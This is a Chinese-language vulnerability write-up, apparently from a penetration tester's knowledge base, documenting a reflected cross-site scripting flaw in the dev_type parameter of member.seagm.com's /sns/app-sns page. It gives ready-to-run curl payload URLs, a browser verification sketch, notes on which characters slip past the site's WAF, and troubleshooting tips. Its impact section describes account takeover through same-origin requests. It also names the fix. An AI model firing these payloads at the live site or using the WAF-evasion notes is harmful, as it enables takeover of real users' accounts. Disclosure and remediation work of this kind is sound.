# member.seagm.com /sns/app-sns dev_type 内联 JS 字符串未转义 → 单引号逃逸 → 零交互同源任意 JS

## 结论

`GET /sns/app-sns`（带 locale 前缀时 `GET /<locale>/sns/app-sns`，如 `/en-my/sns/app-sns`）
在 **origin 参数缺省、或取绝对 URL 形式** 时，会渲染「Continue / Sign-in」中转页，服务端把
`dev_type` 原样拼进内联脚本的字符串字面量：

```html
<script>
var app_display = '<dev_type>';
...
if ('android' == app_display) { ... }
</script>
```

单引号不做 JS 字符串编码，`'` 可闭合字面量、`;` 接任意语句、`//` 注释掉尾部残留。
内联脚本随页面加载即解析（页面自身有约 1s 的自动跳转/回调逻辑），**无需任何点击或交互**。

这是一个 output encoding（输出编码）缺陷：JS 字符串上下文缺少转义，等价于同源任意 JS 执行。

## 前置条件

1. 无需任何 Cookie / 凭据 / Token / 账号；匿名可打。
2. 对受害者而言，其浏览器里存在 `member.<domain>` 的登录态（会话 Cookie `seagm_store_id`，
   `Domain=.<domain>`）即可被同源脚本代操作；纯匿名访问同样能触发执行（只是没有可代操作的会话）。
3. `origin` 不能是 **路径形式**（如 `origin=/sns/app-sns`），否则服务端 302 到 www，不渲染该页。
4. 网络层需直连源站/边缘，挂系统代理时务必 `curl --noproxy '*'`，否则可能落到不同的边缘页造成假阴性。

## 复现步骤

### 1) 服务端回显判据（一发）

```bash
curl --noproxy '*' -sS -D - \
  'https://member.seagm.com/en-my/sns/app-sns?dev_type=x%27%3Bdocument.title%3D%27MIN7480%27%3B%2F%2F' \
  | grep -n "app_display"
```

期望：`HTTP/2 200`，正文含

```js
var app_display = 'x';document.title='MIN7480';//'; ... if ('android' == app_display)
```

判据：**单引号原样落地**（不是 `&#39;`、不是 `\'`、也不是 `%27` 文本）。

### 2) 同源执行判据（必须用真实浏览器）

用 Playwright / Chromium headless 直接打开同一 URL，不做任何点击：

```python
# 伪代码
page.goto(url)
assert page.title() == "MIN7480"
assert page.evaluate("location.origin") == "https://member.seagm.com"
```

期望：`status=200`、`document.title` 变为注入值、`location.origin` 仍是会员域、
console 出现页面自身逻辑的输出（形如 `{"actionType":"snsBack"...}`）。
—— 只看到 HTML 回显不能定性，必须确认脚本在同源上下文真的执行。

### 3) 最小化与无 locale 路径

```bash
# 去掉 app_token、去掉 origin，仍应 200 且回显
curl --noproxy '*' -sS 'https://member.seagm.com/en-my/sns/app-sns?dev_type=x%27%3Balert(1)%3B%2F%2F'
# 无 locale 前缀的同一 handler
curl --noproxy '*' -sS 'https://member.seagm.com/sns/app-sns?dev_type=x%27%3Bdocument.title%3D%27MIN7480%27%3B%2F%2F'
```

### 4) 负控（排除假阳性来源）

```text
origin=/sns/app-sns  → 302 到 www，不渲染该页（此时 dev_type 不进 sink）
dev_type=x           → var app_display = 'x'; ... （基线，无注入）
```

## 判据速查

| 观察 | 判定 |
|---|---|
| 正文含 `var app_display = 'x';document.title=` | 注入成立 |
| 单引号变成 `&#39;` 或 `\'` | 已修复，本条失效 |
| 浏览器里 `document.title` 未变、origin 变了 | 被跳转到 www，重新核对 origin 参数 |
| 请求 403 `cf-mitigated` | 边缘挑战，先过边缘再打 |

## 失败时的常见原因

1. **带了 `origin` 且是路径形式** → 302 到 www，页面根本没渲染，误判为「无回显」。
2. 走了系统代理/IP 代理池 → 拿到边缘或缓存页，`--noproxy '*'` 复测。
3. 载荷里用了 `<script>` / `<img>` 等标签 → CF WAF 直接 403。本条利用面是**纯 JS 语法字符**逃逸，
   不依赖标签注入，别用标签测。
4. 观察方式错：只看 curl 的 HTML 就断言「XSS 不成立」或「成立」——必须真实浏览器验证执行。
5. dev_type 二次编码（`%2527`）→ 页面只得到 `%27` 文本，不闭合。

## WAF 边界（实测）

- 放行：`'`（%27）、`;`、`//`、`=`、`document.title`。
- 403：含 `<script`、`<img` 等标签的载荷。

## 影响

在 `member.<domain>` 源下执行任意 JS，可代受害者已登录会话调用同源接口：
读取/修改账户资料、改绑邮箱、触发改密等 → **账号接管面**。
会话 Cookie 为 HttpOnly 不能直接读，但同源脚本无需读 Cookie 即可发起已认证请求。

## 关联

同主机另一处 output encoding 缺陷（不同参数、不同 sink）：
`/sns/{facebook,google}/login?origin=` → OAuth 回调错误页 `<a href="ORIGIN">` 属性注入
（见 kb `member-seagm-sso-sns-origin-html-attribute-injection-callbac`）。
两处可并存，修复需分别处理；本条是纯 JS 字符串上下文，只需正确做 JS 字符串转义（`\'` 或 JSON 序列化），
不需要 HTML 实体化。